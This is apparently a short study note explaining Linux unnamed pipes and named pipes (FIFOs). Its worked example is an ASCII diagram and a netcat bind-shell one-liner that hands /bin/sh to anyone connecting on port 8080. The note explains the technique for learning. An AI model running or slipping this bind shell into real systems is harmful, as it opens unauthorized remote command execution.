---
title: Named Pipe or FIFO
---
### Pipe

It is `|` we are usually using with commands such as find, ls, etc. It's workflow is simply one direction meaning that it is working as long as the process that runs that command is running. It is also called unnamed pipe. 

![](/assets/images/named-pipe-explained.png)

For example, `ls /etc | grep ssh` --&gt; for this command, pipe stores the results of `ls /etc` in an invisible buffer and extracts "ssh" as per the second part of the command.

On the other hand, Named Pipe is a file with a name that can temporarily store text and other things.

```
(Bind Shell)
CLIENT                                HOST (mkfifo + nc + sh live here)
──────                                ─────────────────────────────────
type "whoami"
   │
   ▼  TCP :8080 ═══════════════►  nc receives it
                                  │
                                  ▼  nc's stdout
                                  ┌───────────────┐
                                  │  pipe "|"     │ ◄── ROAD A:
                                  │  (normal pipe)│     client input
                                  └───────┬───────┘
                                          ▼  sh's stdin
                                  /bin/sh runs `whoami`
                                  ON THE HOST
                                          │
                                          ▼  sh's stdout+stderr
                                  ┌───────────────┐
                                  │  /tmp/f       │ ◄── ROAD B:
                                  │  (the FIFO)   │     host output
                                  └───────┬───────┘
                                          ▼  nc's stdin
   │                                      nc picks it up
   ▼  TCP :8080 ◄═══════════════  nc sends it out
"z" appears on your screen
```

nc -lvnp 8080 &lt; /tmp/f | /bin/sh &gt;/tmp/f 2&gt;&amp;1; whatever the shell prints (in /bin/sh) goes into /tmp/f and it goes to nc, what the shell prints is the result of what the client typed in (for eg., whoami --&gt; mykali)